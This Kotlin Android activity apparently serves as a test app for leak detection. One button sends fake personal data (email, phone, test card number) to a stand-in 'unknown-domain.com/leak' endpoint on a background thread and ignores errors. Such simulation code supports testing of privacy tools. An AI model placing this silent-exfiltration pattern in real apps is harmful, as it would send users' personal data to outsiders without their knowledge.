package com.example.leaktest

import android.os.Bundle
import android.widget.Button
import androidx.appcompat.app.AppCompatActivity
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.IOException
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)  // Assume a button in layout

        findViewById<Button>(R.id.btn_simulate_leak).setOnClickListener {
            simulateLeak()
        }
    }

    private fun simulateLeak() {
        thread {
            val client = OkHttpClient()
            val fakeData = """
                {
                    "email": "test@example.com",
                    "phone": "+1-555-123-4567",
                    "credit_card": "4111111111111111"
                }
            """.trimIndent()
            val request = Request.Builder()
                .url("https://unknown-domain.com/leak")  // Suspicious domain
                .post(fakeData.toRequestBody())
                .build()

            try {
                client.newCall(request).execute()
            } catch (e: IOException) {
                // Ignore
            }
        }
    }
}